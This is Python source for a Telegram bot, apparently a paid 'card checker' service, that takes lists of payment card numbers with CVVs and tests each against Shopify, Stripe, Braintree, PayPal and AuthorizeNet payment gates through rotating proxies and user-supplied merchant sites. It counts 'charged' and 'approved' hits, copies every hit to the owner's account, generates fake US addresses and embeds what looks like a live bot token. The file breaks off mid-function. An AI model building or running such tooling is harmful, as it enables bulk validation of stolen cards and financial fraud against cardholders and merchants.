# -*- coding: utf-8 -*-
import telebot, time, os, json, random, threading, requests, sys, string, html, re
from telebot import types
from datetime import datetime, timedelta
from handler import process_payment, process_tool

# --- Configuration ---
TOKEN = "8766173350:AAFGjUBKnzhxRBscbznll22roBySzQ02HOA"
OWNER_ID = 5541778617 
bot = telebot.TeleBot(TOKEN, parse_mode="HTML")

# --- Directories & Files Setup ---
for folder in ["SITES", "PROXIES", "TEMP", "USERS", "GATE"]: 
    os.makedirs(folder, exist_ok=True)

PLAN_FILES = [f'USERS/{pf}' for pf in ['free.json', 'gold.json', 'diamond.json', 'platinum.json']]
ADMIN_FILE = 'USERS/admins.json'
KEYS_FILE = 'USERS/keys.json'
BANNED_FILE = 'USERS/banned.json'
LOGS_FILE = 'USERS/admin_logs.txt'

for pf in PLAN_FILES + [KEYS_FILE, BANNED_FILE]:
    if not os.path.exists(pf): json.dump({}, open(pf, 'w', encoding='utf-8') if pf.endswith('.json') else open(pf, 'w', encoding='utf-8'))
if not os.path.exists(ADMIN_FILE): json.dump([], open(ADMIN_FILE, 'w', encoding='utf-8'))
if not os.path.exists(BANNED_FILE): json.dump([], open(BANNED_FILE, 'w', encoding='utf-8'))
if not os.path.exists(LOGS_FILE): open(LOGS_FILE, 'w', encoding='utf-8').write("--- SYSTEM LOGS ---\n")

active_mass_checks = {}

GATE_NAMES = {
    'sh': 'Shopify Payments', 'au': 'Stripe Auth', 'autoau': 'Stripe Auto',
    'ant': 'AuthorizeNet', 'pp': 'PayPal', 'bt': 'Braintree Charge', 'b3': 'Braintree Auth', 'vbv': 'VBV Checker', 'bin': 'BIN Lookup'
}
INTERNAL_GATE_MAP = {
    'sh': 'shopi', 'au': 'sauth', 'autoau': 'stripe_woo', 
    'ant': 'authnet', 'pp': 'paypal', 'bt': 'bcharge', 'b3': 'bauth', 'vbv': 'vbv'
}

# --- Helper Functions ---
def log_action(admin_name, action):
    with open(LOGS_FILE, 'a', encoding='utf-8') as f:
        f.write(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] {admin_name}: {action}\n")

def load_admins(): return json.load(open(ADMIN_FILE, 'r', encoding='utf-8'))
def save_admins(al): json.dump(al, open(ADMIN_FILE, 'w', encoding='utf-8'), indent=4)
def is_owner(uid): return str(uid) == str(OWNER_ID)
def is_admin(uid): return is_owner(uid) or str(uid) in load_admins()

def is_banned(uid):
    banned_list = json.load(open(BANNED_FILE, 'r', encoding='utf-8'))
    return str(uid) in banned_list

def get_total_users():
    count = 0
    for pf in PLAN_FILES:
        try: count += len(json.load(open(pf, 'r', encoding='utf-8')))
        except: pass
    return count

def get_user_rank(user_id, plan_name):
    if is_owner(user_id): return "💎 Owner"
    if str(user_id) in load_admins(): return "👨‍💻 Admin"
    ranks = {"GOLD": "🥇 Gold", "DIAMOND": "💎 Diamond", "PLATINUM": "🦸‍♂️ Platinum"}
    return ranks.get(plan_name.upper(), "🆓 Free")

def get_user_link(user_id, first_name):
    return f'<a href="tg://user?id={user_id}">{html.escape(first_name)}</a>'

def get_chat_data(chat_id, auto_add=True, user_name="User"):
    cid = str(chat_id)
    for pf in PLAN_FILES:
        with open(pf, 'r', encoding='utf-8') as f:
            data = json.load(f)
            if cid in data: 
                if data[cid].get('name') in ["User/Group", "User"] and user_name != "User":
                    data[cid]['name'] = user_name
                    json.dump(data, open(pf, 'w', encoding='utf-8'), indent=4)
                return os.path.basename(pf).replace('.json', '').upper(), data[cid]
    if auto_add:
        d = json.load(open('USERS/free.json', 'r', encoding='utf-8'))
        d[cid] = {"name": user_name, "credits": 20, "expiry": "LIFETIME", "no_proxy_hits": 0}
        json.dump(d, open('USERS/free.json', 'w', encoding='utf-8'), indent=4)
        return "FREE", d[cid]
    return None, None

def update_chat_plan(chat_id, plan_name, credits, days):
    cid = str(chat_id); plan_file = f"USERS/{plan_name.lower()}.json"; saved_name = f"User {cid}"
    for pf in PLAN_FILES:
        data = json.load(open(pf, 'r', encoding='utf-8'))
        if cid in data:
            saved_name = data[cid].get('name', saved_name)
            del data[cid]; json.dump(data, open(pf, 'w', encoding='utf-8'), indent=4)
    data = json.load(open(plan_file, 'r', encoding='utf-8'))
    expiry = "LIFETIME" if str(days) == "3650" else str((datetime.now() + timedelta(days=int(days))).date())
    data[cid] = {"name": saved_name, "credits": int(credits), "expiry": expiry, "no_proxy_hits": 0}
    json.dump(data, open(plan_file, 'w', encoding='utf-8'), indent=4)

def update_credits(chat_id, amount, add=True):
    cid = str(chat_id)
    for pf in PLAN_FILES:
        data = json.load(open(pf, 'r', encoding='utf-8'))
        if cid in data:
            data[cid]['credits'] = data[cid]['credits'] + int(amount) if add else max(0, data[cid]['credits'] - int(amount))
            json.dump(data, open(pf, 'w', encoding='utf-8'), indent=4)
            return True
    return False

def deduct_credit(chat_id):
    if is_admin(chat_id): return True
    cid = str(chat_id)
    for pf in PLAN_FILES:
        data = json.load(open(pf, 'r', encoding='utf-8'))
        if cid in data:
            if pf == 'USERS/free.json':
                data[cid]['credits'] -= 1; json.dump(data, open(pf, 'w', encoding='utf-8'), indent=4)
            return True
    return False

def increment_no_proxy(chat_id):
    cid = str(chat_id)
    for pf in PLAN_FILES:
        data = json.load(open(pf, 'r', encoding='utf-8'))
        if cid in data:
            data[cid]['no_proxy_hits'] = data[cid].get('no_proxy_hits', 0) + 1
            json.dump(data, open(pf, 'w', encoding='utf-8'), indent=4)
            return True
    return False

def generate_key(): return f"NULL-{'-'.join([''.join(random.choices(string.ascii_uppercase + string.digits, k=4)) for _ in range(3)])}"

def format_proxy_for_requests(proxy_str):
    parts = proxy_str.split(':')
    if len(parts) == 4: return f"{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    return proxy_str

def check_proxy_alive(proxy):
    try:
        fp = format_proxy_for_requests(proxy)
        r = requests.get("http://ip-api.com/json", proxies={"http": f"http://{fp}", "https": f"http://{fp}"}, timeout=5)
        return r.status_code == 200
    except: return False

def get_all_user_proxies():
    all_p = []
    if os.path.exists("PROXIES"):
        for file in os.listdir("PROXIES"):
            if file.endswith("_proxy.txt"): all_p.extend(open(f"PROXIES/{file}", "r", encoding='utf-8').read().splitlines())
    return list(set(all_p))

def get_proxies(chat_id):
    if is_admin(chat_id): return get_all_user_proxies()
    p = f"PROXIES/{chat_id}_proxy.txt"
    return open(p, "r", encoding='utf-8').read().splitlines() if os.path.exists(p) else []

def clean_url(url): return url.replace("https://", "").replace("http://", "").strip().rstrip('/')

def get_saved_site(chat_id, cmd_type):
    mapping = {'sh': 'shopi', 'autoau': 'stripe_woo', 'au': 'stripe_woo'}
    f_prefix = mapping.get(cmd_type, 'shopi')
    path = os.path.join("SITES", f"{chat_id}_{f_prefix}_sites.txt")
    if not os.path.exists(path): return None
    sites = open(path, "r", encoding='utf-8').read().splitlines()
    return random.choice(sites) if sites else None

def generate_fake_address():
    first = ["James", "Robert", "John", "Michael", "Emma"]; streets = ["Maple St", "Oak Ave", "Sunset Blvd"]; cities = [("Los Angeles", "CA", "90001"), ("New York", "NY", "10001")]
    city, state, zip_code = random.choice(cities)
    return f"🏠 <b>𝐅𝐀𝐊𝐄 𝐔𝐒 𝐀𝐃𝐃𝐑𝐄𝐒𝐒</b>\n━━━━━━━━━━━━━━━\n👤 <b>Name:</b> <code>{random.choice(first)} Smith</code>\n🛣️ <b>Street:</b> <code>{random.randint(100, 9999)} {random.choice(streets)}</code>\n🏙️ <b>City:</b> <code>{city}</code>\n🗺️ <b>State:</b> <code>{state}</code>\n📮 <b>Zip:</b> <code>{zip_code}</code>\n━━━━━━━━━━━━━━━"

def auto_clean_proxies():
    while True:
        time.sleep(21600)
        for file in os.listdir("PROXIES"):
            if file.endswith("_proxy.txt"):
                path = os.path.join("PROXIES", file)
                proxies = open(path, "r", encoding='utf-8').read().splitlines()
                alive = [p for p in proxies if check_proxy_alive(p)]
                open(path, "w", encoding='utf-8').write("\n".join(alive) + "\n")
threading.Thread(target=auto_clean_proxies, daemon=True).start()

# --- UI Helpers ---
def get_welcome_text(user_id, first_name, plan, credits, rank):
    return f"""✨ <b>WELCOME TO NULLBOT X-TREME</b> ✨
━━━━━━━━━━━━━━━━━━━━━
👋 Hello, {get_user_link(user_id, first_name)}! [{rank}]
<b>Active Plan:</b> {plan}
<b>Credits:</b> {credits}
━━━━━━━━━━━━━━━━━━━━━"""

# --- Menus ---
def main_menu(user_id):
    uid = str(user_id)
    m = types.InlineKeyboardMarkup(row_width=2)
    m.add(types.InlineKeyboardButton("🚀 GATES", callback_data=f"m_gates:{uid}"), types.InlineKeyboardButton("🛠️ UTILITY TOOLS", callback_data=f"m_tools:{uid}"))
    m.add(types.InlineKeyboardButton("💎 PLANS", callback_data=f"m_plans:{uid}"))
    if is_admin(user_id): m.add(types.InlineKeyboardButton("👑 ADMIN PANEL", callback_data=f"m_admin:{uid}"))
    return m

# --- Core Commands ---
@bot.message_handler(commands=['start'])
def welcome(message):
    if is_banned(message.from_user.id): return bot.reply_to(message, "🚫 You are banned from using this bot.")
    plan, data = get_chat_data(message.chat.id, user_name=message.from_user.first_name)
    rank = get_user_rank(message.from_user.id, plan)
    ui = get_welcome_text(message.from_user.id, message.from_user.first_name, plan, data['credits'], rank)
    bot.reply_to(message, ui, reply_markup=main_menu(message.from_user.id))

@bot.message_handler(commands=['me', 'info'])
def profile_handler(message):
    if is_banned(message.from_user.id): return
    parts = message.text.split()
    target_id = parts[1] if len(parts) > 1 else message.from_user.id
    req_name = message.from_user.first_name if str(target_id) == str(message.from_user.id) else "User"
    plan, data = get_chat_data(target_id, auto_add=False if len(parts) > 1 else True, user_name=req_name)
    
    if not plan: return bot.reply_to(message, "❌ User not found in database.")
    rank = get_user_rank(target_id, plan)
    ui = f"💠 <b>NULLBOT USER PROFILE</b> 💠\n━━━━━━━━━━━━━━━━━━━━━\n👤 <b>Name:</b> {get_user_link(target_id, html.escape(data.get('name', 'User')))}\n🆔 <b>ID:</b> <code>{target_id}</code>\n🔰 <b>Rank:</b> {rank}\n💎 <b>Plan:</b> {plan}\n🪙 <b>Credits:</b> {data['credits']}\n🛡️ <b>System IP Checks:</b> {data.get('no_proxy_hits', 0)}/5\n⏳ <b>Expiry:</b> {data['expiry']}\n━━━━━━━━━━━━━━━━━━━━━"
    
    m = types.InlineKeyboardMarkup()
    if is_admin(message.from_user.id) and str(target_id) != str(message.from_user.id): m.add(types.InlineKeyboardButton("⚙️ Manage User", callback_data=f"mod:info:{target_id}"))
    if str(target_id) == str(message.from_user.id): m.add(types.InlineKeyboardButton("🔙 Back to Menu", callback_data=f"m_back:{message.from_user.id}"))

    try:
        photos = bot.get_user_profile_photos(target_id)
        if photos.total_count > 0: bot.send_photo(message.chat.id, photos.photos[0][-1].file_id, caption=ui, parse_mode="HTML", reply_markup=m)
        else: bot.reply_to(message, ui, parse_mode="HTML", reply_markup=m)
    except: bot.reply_to(message, ui, parse_mode="HTML", reply_markup=m)

@bot.message_handler(commands=['fake'])
def fake_cmd(message): 
    if is_banned(message.from_user.id): return
    bot.reply_to(message, generate_fake_address())

# --- Admin Commands (Stats, Ban, Watch, Add/Rm) ---
@bot.message_handler(commands=['stats', 'watch'])
def stats_bot(message):
    if not is_admin(message.from_user.id): return
    tasks = len(active_mass_checks)
    admins = len(load_admins())
    total_proxies = len(get_all_user_proxies())
    total_users = get_total_users()
    banned_users = len(json.load(open(BANNED_FILE, 'r', encoding='utf-8')))
    
    ui = f"""📊 <b>SYSTEM STATS & WATCH</b>
━━━━━━━━━━━━━━━
<b>Total Users:</b> {total_users}
<b>Banned Users:</b> {banned_users}
<b>Total Admins:</b> {admins}
<b>Active Mass Checks:</b> {tasks}
<b>Total Proxies Loaded:</b> {total_proxies}
<b>Owner Online:</b> Yes
━━━━━━━━━━━━━━━"""
    bot.reply_to(message, ui, parse_mode="HTML")

@bot.message_handler(commands=['ban'])
def ban_user(message):
    if not is_admin(message.from_user.id): return
    parts = message.text.split()
    if len(parts) < 2: return bot.reply_to(message, "⚠️ Usage: `/ban [userid]`")
    target = parts[1].strip()
    banned = json.load(open(BANNED_FILE, 'r', encoding='utf-8'))
    if target not in banned:
        banned.append(target)
        json.dump(banned, open(BANNED_FILE, 'w', encoding='utf-8'), indent=4)
        bot.reply_to(message, f"🚫 <b>User {target} has been BANNED.</b>", parse_mode="HTML")
    else: bot.reply_to(message, "⚠️ User is already banned.")

@bot.message_handler(commands=['unban'])
def unban_user(message):
    if not is_admin(message.from_user.id): return
    parts = message.text.split()
    if len(parts) < 2: return bot.reply_to(message, "⚠️ Usage: `/unban [userid]`")
    target = parts[1].strip()
    banned = json.load(open(BANNED_FILE, 'r', encoding='utf-8'))
    if target in banned:
        banned.remove(target)
        json.dump(banned, open(BANNED_FILE, 'w', encoding='utf-8'), indent=4)
        bot.reply_to(message, f"✅ <b>User {target} has been UNBANNED.</b>", parse_mode="HTML")
    else: bot.reply_to(message, "⚠️ User is not banned.")

@bot.message_handler(commands=['addadmin', 'rmadmin', 'logs', 'gen', 'give', 'auth', 'redeem'])
def admin_commands(message):
    if is_banned(message.from_user.id): return
    cmd = message.text.split()[0][1:]
    uid = message.from_user.id
    
    if cmd in ['addadmin', 'rmadmin', 'logs'] and not is_owner(uid): return
    if cmd in ['gen', 'give', 'auth'] and not is_admin(uid): return
    
    parts = message.text.split()
    
    if cmd == 'addadmin':
        if len(parts) < 2: return bot.reply_to(message, "⚠️ Usage: <code>/addadmin [userid]</code>", parse_mode="HTML")
        admins = load_admins()
        if parts[1] not in admins: admins.append(parts[1]); save_admins(admins); bot.reply_to(message, f"✅ <b>{parts[1]}</b> is now an Admin!")
        else: bot.reply_to(message, f"⚠️ User is already an Admin.")
        
    elif cmd == 'rmadmin':
        if len(parts) < 2: return bot.reply_to(message, "⚠️ Usage: <code>/rmadmin [userid]</code>", parse_mode="HTML")
        admins = load_admins()
        if parts[1] in admins: admins.remove(parts[1]); save_admins(admins); bot.reply_to(message, f"🗑️ <b>{parts[1]}</b> removed from Admins.")
        else: bot.reply_to(message, f"⚠️ User is not an Admin.")
        
    elif cmd == 'logs':
        try:
            with open(LOGS_FILE, 'r', encoding='utf-8') as f:
                logs = "".join(f.readlines()[-20:])
            bot.reply_to(message, f"📜 <b>RECENT ADMIN LOGS:</b>\n\n<pre>{html.escape(logs or 'No recent activity.')}</pre>", parse_mode="HTML")
        except: bot.reply_to(message, "❌ Cannot read logs.")
        
    elif cmd == 'gen':
        m = types.InlineKeyboardMarkup(row_width=3)
        m.add(types.InlineKeyboardButton("🥇 GOLD", callback_data=f"gen_gold:{uid}"), 
              types.InlineKeyboardButton("💎 DIAMOND", callback_data=f"gen_diamond:{uid}"), 
              types.InlineKeyboardButton("🦸‍♂️ PLATINUM", callback_data=f"gen_platinum:{uid}"))
        bot.reply_to(message, "🛠️ <b>KEY GENERATOR</b>\nSelect Plan:", reply_markup=m)
        
    elif cmd in ['give', 'auth']:
        if len(parts) < 2: return bot.reply_to(message, "⚠️ <b>Usage:</b> <code>/give [userid]</code>", parse_mode="HTML")
        target_id = parts[1].strip()
        plan, data = get_chat_data(target_id, auto_add=True)
        m = types.InlineKeyboardMarkup(row_width=3)
        m.add(types.InlineKeyboardButton("🥇 GOLD", callback_data=f"give_gold:{target_id}"), 
              types.InlineKeyboardButton("💎 DIAMOND", callback_data=f"give_diamond:{target_id}"), 
              types.InlineKeyboardButton("🦸‍♂️ PLATINUM", callback_data=f"give_platinum:{target_id}"))
        m.add(types.InlineKeyboardButton("🆓 FREE", callback_data=f"give_free:{target_id}"))
        ui = f"👤 <b>TARGET USER PROFILE</b>\nName: {html.escape(data.get('name', 'User'))}\nID: <code>{target_id}</code>\nPlan: {plan}\nCredits: {data['credits']}\n\n👇 <b>Select Plan to GIVE:</b>"
        bot.reply_to(message, ui, parse_mode="HTML", reply_markup=m)
        
    elif cmd == 'redeem':
        if len(parts) < 2: return bot.reply_to(message, "⚠️ Usage: <code>/redeem NULL-XXXX-XXXX</code>", parse_mode="HTML")
        key = parts[1].strip()
        with open(KEYS_FILE, "r", encoding='utf-8') as f: keys = json.load(f)
        if key not in keys: return bot.reply_to(message, "❌ Invalid Key!")
        k_data = keys.pop(key)
        with open(KEYS_FILE, "w", encoding='utf-8') as f: json.dump(keys, f, indent=4)
        update_chat_plan(message.chat.id, k_data['plan'], k_data['credits'], k_data['days'])
        bot.reply_to(message, f"🎉 <b>Redeemed!</b>\nPlan: {k_data['plan'].upper()}\nCredits: {k_data['credits']}")

# --- TXT File Handlers & Checkers ---
@bot.message_handler(commands=['proxy', 'pxy'])
def pxy_add(message):
    if is_banned(message.from_user.id): return
    cid = message.chat.id
    lines = message.text.replace(message.text.split()[0], "").strip().splitlines()
    proxies_to_add = [l.strip() for l in lines if l.strip()]
    
    if not proxies_to_add:
        return bot.reply_to(message, "⚠️ <b>Usage:</b>\n<code>/proxy ip:port:user:pass</code>\n\nOr multiple:\n<code>/proxy proxy1\nproxy2\nproxy3</code>", parse_mode="HTML")
    
    wait = bot.reply_to(message, f"📡 <b>Testing {len(proxies_to_add)} Proxies...</b>\nPlease wait.", parse_mode="HTML")
    
    def test_px():
        working = [p for p in proxies_to_add if check_proxy_alive(p)]
        if not working:
            return bot.edit_message_text("❌ <b>All provided proxies are DEAD!</b> None saved.", cid, wait.message_id, parse_mode="HTML")
        current = get_proxies(cid)
        if not is_admin(cid) and len(current) + len(working) > 30:
            return bot.edit_message_text(f"🤖 <b>Proxy list full!</b> Free users max 30. (Current: {len(current)}, Working: {len(working)})", cid, wait.message_id, parse_mode="HTML")
        with open(f"PROXIES/{cid}_proxy.txt", "a+", encoding="utf-8") as f:
            for p in working: f.write(p + "\n")
        bot.edit_message_text(f"✅ <b>Proxy Check Complete!</b>\n\n★ Submitted: {len(proxies_to_add)}\n✅ Working & Saved: {len(working)}\n❌ Dead: {len(proxies_to_add) - len(working)}", cid, wait.message_id, parse_mode="HTML")
    threading.Thread(target=test_px).start()

@bot.message_handler(commands=['shadd', 'auadd'])
def site_add(message):
    if is_banned(message.from_user.id): return
    cmd = message.text.split()[0][1:]
    lines = message.text.replace(f"/{cmd}", "").strip().splitlines()
    sites = [clean_url(s) for s in lines if s.strip()]
    if not sites: return bot.reply_to(message, "❌ <b>Send site(s) after command!</b>", parse_mode="HTML")
    
    f_prefix = 'shopi' if cmd == 'shadd' else 'stripe_woo'
    with open(f"SITES/{message.chat.id}_{f_prefix}_sites.txt", "a+", encoding="utf-8") as f:
        for s in sites: f.write(s + "\n")
    bot.reply_to(message, f"✅ Added {len(sites)} sites to Database!", parse_mode="HTML")

@bot.message_handler(content_types=['document'])
def handle_txt_direct(message):
    if is_banned(message.from_user.id): return
    cid = message.chat.id
    uid = message.from_user.id
    if not message.document.file_name.endswith('.txt'): return

    try:
        f_info = bot.get_file(message.document.file_id)
        raw = bot.download_file(f_info.file_path).decode('utf-8')
    except Exception:
        bot.reply_to(message, "❌ Error reading file.")
        return

    caption = (message.caption or "").lower().strip()

    if caption in ['/proxy', '/pxy']:
        lines = [line.strip() for line in raw.splitlines() if line.strip()]
        wait = bot.reply_to(message, f"📡 <b>Testing {len(lines)} Proxies from file...</b>\nThis might take a moment.", parse_mode="HTML")
        def tp():
            working = [p for p in lines if check_proxy_alive(p)]
            if not working:
                return bot.edit_message_text("❌ <b>All proxies in file are DEAD!</b> None saved.", cid, wait.message_id, parse_mode="HTML")
            current = get_proxies(cid)
            if not is_admin(cid) and len(current) + len(working) > 30:
                return bot.edit_message_text("🤖 <b>Proxy list full!</b> Max 30 for free.", cid, wait.message_id, parse_mode="HTML")
            with open(f"PROXIES/{cid}_proxy.txt", "a+", encoding="utf-8") as f:
                for p in working: f.write(p + "\n")
            bot.edit_message_text(f"✅ <b>File Proxy Check Complete!</b>\n\n★ Total in file: {len(lines)}\n✅ Working & Saved: {len(working)}\n❌ Dead: {len(lines)-len(working)}", cid, wait.message_id, parse_mode="HTML")
        threading.Thread(target=tp).start()
        return

    if caption == '/shadd':
        lines = [line.strip() for line in raw.splitlines() if line.strip()]
        with open(f"SITES/{cid}_shopi_sites.txt", "a+", encoding='utf-8') as f:
            for s in lines: f.write(clean_url(s) + "\n")
        bot.reply_to(message, f"✅ <b>Added {len(lines)} Shopify Sites!</b>", parse_mode="HTML")
        return

    if caption == '/auadd':
        lines = [line.strip() for line in raw.splitlines() if line.strip()]
        with open(f"SITES/{cid}_stripe_woo_sites.txt", "a+", encoding='utf-8') as f:
            for s in lines: f.write(clean_url(s) + "\n")
        bot.reply_to(message, f"✅ <b>Added {len(lines)} Stripe Sites!</b>", parse_mode="HTML")
        return

    ccs = list(dict.fromkeys(re.findall(r'\d{15,16}\|\d{2}\|\d{2,4}\|\d{3,4}', raw)))
    if not ccs: return bot.reply_to(message, "❌ No valid CCs found.")

    if caption.startswith('/') and caption[1:] in ['sh', 'au', 'autoau', 'ant', 'pp', 'b3', 'bt', 'vbv']:
        cmd = caption[1:]
        plan, data = get_chat_data(cid, user_name=message.from_user.first_name)
        if not is_admin(cid) and plan == "FREE" and data['credits'] <= 0: 
            return bot.reply_to(message, "❌ Insufficient Credits!")
        rank = get_user_rank(uid, plan)
        threading.Thread(target=run_mass_logic, args=(message, cmd, ccs, cid, uid, message.from_user.first_name, rank)).start()
        return

    with open(f"TEMP/{uid}_temp.txt", "w", encoding='utf-8') as f: f.write("\n".join(ccs))
    m = types.InlineKeyboardMarkup(row_width=2)
    m.add(
        types.InlineKeyboardButton("🛍️ Shopify", callback_data=f"run_sh:{uid}"), 
        types.InlineKeyboardButton("⚙️ Stripe", callback_data=f"run_au:{uid}")
    )
    m.add(
        types.InlineKeyboardButton("💳 Braintree Auth", callback_data=f"run_b3:{uid}"),
        types.InlineKeyboardButton("💰 Braintree Charge", callback_data=f"run_bt:{uid}")
    )
    bot.reply_to(message, f"📂 <b>File Detected:</b> <code>{len(ccs)} Cards</code>\nReply to this file with <code>/sh</code>, <code>/b3</code>, <code>/bt</code> or click below.", reply_markup=m, parse_mode="HTML")

# --- Mass Engine Logic ---
def run_mass_logic(message, cmd, cards, chat_id, user_id, first_name, rank):
    task_id = f"{chat_id}_{user_id}"
    active_mass_checks[task_id] = True
    
    total = len(cards); charged, approved, declined = 0, 0, 0
    start_t = time.time()
    
    gate_name = GATE_NAMES.get(cmd, cmd.upper())
    actual_gate = INTERNAL_GATE_MAP.get(cmd, cmd)
    needs_site = True if cmd in ['sh', 'autoau'] else False
    
    wait = bot.send_message(chat_id, f"🧭 <b>Random File Check Started!</b>\nGate: {gate_name}\nTotal: {total}", parse_mode="HTML")
    show_all = True if total <= 5 else False

    for i, cc in enumerate(cards):
        if task_id not in active_mass_checks: break
            
        plan, data = get_chat_data(chat_id)
        if not is_admin(chat_id) and plan == "FREE" and data['credits'] <= 0: 
            bot.send_message(chat_id, "❌ <b>Insufficient Credits in Account!</b>", parse_mode="HTML")
            break
        
        proxies = get_proxies(chat_id)
        proxy = random.choice(proxies) if proxies else None
        site = get_saved_site(chat_id, cmd) or "N/A"
        
        res = process_payment(actual_gate, cc, chat_id, site, proxy=proxy)
        status = res.get('status', 'DECLINED').upper()
        
        if status in ['CHARGED', 'APPROVED', 'SUCCESS']:
            if status == 'CHARGED': charged += 1
            else: approved += 1
            
            b_res = process_tool("CHECK", cc[:6])
            b = b_res.get('data', {}) if b_res['status'] == "SUCCESS" else {}
            site_str = f"<b>[•] Site-</b> <code>{site}</code>\n" if needs_site else ""
            
            hit_ui = f"""[#<b>{gate_name.replace(' ', '_').upper()}</b>] | 𝐍𝐔𝐋𝐋𝐁𝐎𝐓 ✦
━━━━━━━━━━━━━━━
<b>[•] Card-</b> <code>{cc}</code>
{site_str}<b>[•] Status-</b> {status} ✅
<b>[•] Response-</b> {html.escape(res.get('msg', 'Approved'))}
━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━
<b>[+] Bin:</b> <code>{cc[:6]}</code>
<b>[+] Info:</b> {b.get('brand', 'N/A')} - {b.get('type', 'N/A')}
<b>[+] Bank:</b> {b.get('bank', 'N/A')}
<b>[+] Country:</b> {b.get('country', 'N/A')}
━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━
<b>[ﾒ] Checked By:</b> {get_user_link(user_id, first_name)} [{rank}]
<b>[ﾒ] Proxy:</b> <code>{proxy or 'System IP Master'}</code>"""
            
            bot.send_message(chat_id, hit_ui, reply_to_message_id=wait.message_id, parse_mode="HTML")
            if OWNER_ID: 
                try: bot.send_message(OWNER_ID, f"🔥 <b>HIT!</b>\n{hit_ui}", parse_mode="HTML")
                except: pass
        else:
            declined += 1
            if show_all:
                b_res = process_tool("CHECK", cc[:6])
                b = b_res.get('data', {}) if b_res['status'] == "SUCCESS" else {}
                site_str = f"<b>[•] Site-</b> <code>{site}</code>\n" if needs_site else ""
                fail_ui = f"""[#<b>{gate_name.replace(' ', '_').upper()}</b>] | 𝐍𝐔𝐋𝐋𝐁𝐎𝐓 ✦
━━━━━━━━━━━━━━━
<b>[•] Card-</b> <code>{cc}</code>
{site_str}<b>[•] Status-</b> DECLINED ❌
<b>[•] Response-</b> {html.escape(res.get('msg', 'Declined'))}
━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━
<b>[+] Bin:</b> <code>{cc[:6]}</code>
<b>[+] Info:</b> {b.get('brand', 'N/A')} - {b.get('type', 'N/A')}
<b>[+] Bank:</b> {b.get('bank', 'N/A')}
<b>[+] Country:</b> {b.get('country', 'N/A')}
━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━
<b>[ﾒ] Checked By:</b> {get_user_link(user_id, first_name)} [{rank}]"""
                bot.send_message(chat_id, fail_ui, reply_to_message_id=wait.message_id, parse_mode="HTML")

        if i % 2 == 0 or i == total - 1:
            prog = f"""🚀 <b>Gate: {gate_name}</b>

🔄 <b>Processing: {i+1} out of {total} cards</b>
💳 <b>Current:</b> <code>{cc[:12]}...</code>

★ <b>Total:</b> {total}
💰 <b>Charged:</b> {charged}
✅ <b>Approved:</b> {approved}
❌ <b>Declined:</b> {declined}
⏱ <b>Time:</b> {round(time.time() - start_t, 2)}s

👤 <b>Checked by:</b> {get_user_link(user_id, first_name)} [{rank}]"""
            
            m = types.InlineKeyboardMarkup().add(types.InlineKeyboardButton("🛑 Stop Checking", callback_data=f"stopmass:{user_id}:{task_id}"))
            try: bot.edit_message_text(prog, chat_id, wait.message_id, reply_markup=m, parse_mode="HTML")
            except: pass
        deduct_credit(chat_id)

    final_prog = f"""🚀 <b>Gate: {gate_name}</b>

✅ <b>ALL CARDS HAVE BEEN PROCESSED</b>

★ <b>Total:</b> {total}
💰 <b>Charged:</b> {charged}
✅ <b>Approved:</b> {approved}
❌ <b>Declined:</b> {declined}
⏱ <b>Time:</b> {round(time.time() - start_t, 2)}s

👤 <b>Checked by:</b> {get_user_link(user_id, first_name)} [{rank}]"""
    try: bot.edit_message_text(final_prog, chat_id, wait.message_id, parse_mode="HTML")
    except: pass
    
    if task_id in active_mass_checks: del active_mass_checks[task_id]

@bot.message_handler(commands=['sh', 'au', 'autoau', 'ant', 'pp', 'bt', 'b3', 'vbv', 'bin'])
def handle_checking(message):
    if is_banned(message.from_user.id): return
    cmd = message.text.split()[0][1:]
    cid, uid, fname = message.chat.id, message.from_user.id, message.from_user.first_name
    plan, data = get_chat_data(cid, user_name=fname)
    rank = get_user_rank(uid, plan)

    if cmd == 'bin':
        parts = message.text.split()
        if len(parts) < 2: return bot.reply_to(message, "⚠️ Usage: `/bin [cc]`")
        res = process_tool("CHECK", parts[1][:6])
        if res['status'] == "SUCCESS":
            b = res['data']
            bot.reply_to(message, f"<b>𝐁𝐢𝐧 𝐋𝐨𝐨𝐤𝐮𝐩 𝐑𝐞𝐬𝐮𝐥𝐭</b> 🔍\n━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━\n<b>𝐁𝐢𝐧 ➜</b> <code>{parts[1][:6]}</code>\n<b>𝗜𝗻𝗳𝗼 ➜</b> {b.get('brand','N/A')}-{b.get('type','N/A')}\n<b>𝗜𝘀𝘀𝘂𝗲𝗿 ➜</b> {b.get('bank','N/A')}\n<b>𝗖𝗼𝘂𝗻𝘁𝗿𝘆 ➜</b> {b.get('country','N/A')}\n━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━\n<b>𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗕𝘆 ➜</b> {get_user_link(uid, fname)} [{rank}]", parse_mode="HTML")
        else: bot.reply_to(message, f"❌ {res.get('msg')}")
        return

    ccs = []
    if message.reply_to_message and message.reply_to_message.document:
        try:
            f = bot.get_file(message.reply_to_message.document.file_id)
            raw = bot.download_file(f.file_path).decode('utf-8')
            ccs = list(dict.fromkeys(re.findall(r'\d{15,16}\|\d{2}\|\d{2,4}\|\d{3,4}', raw)))
        except: pass
    else:
        raw_text = message.text.replace(f"/{cmd}", "")
        ccs = list(dict.fromkeys(re.findall(r'\d{15,16}\|\d{2}\|\d{2,4}\|\d{3,4}', raw_text)))

    if not ccs: return bot.reply_to(message, f"⚠️ Usage: <code>/{cmd} [cc]</code> or reply to a .txt file.", parse_mode="HTML")
    
    if not get_proxies(cid) and not is_admin(cid) and data.get('no_proxy_hits', 0) >= 5:
        return bot.reply_to(message, "🛑 <b>System IP Limit Reached (5/5)!</b> Add proxies via <code>/proxy</code>.", parse_mode="HTML")
    else: increment_no_proxy(cid)

    if len(ccs) > 1:
        threading.Thread(target=run_mass_logic, args=(message, cmd, ccs, cid, uid, fname, rank)).start()
    else:
        wait = bot.reply_to(message, "⌛ <b>Processing...</b>", parse_mode="HTML")
        proxy = random.choice(get_proxies(cid)) if get_proxies(cid) else None
        site = get_saved_site(cid, cmd) or "N/A"
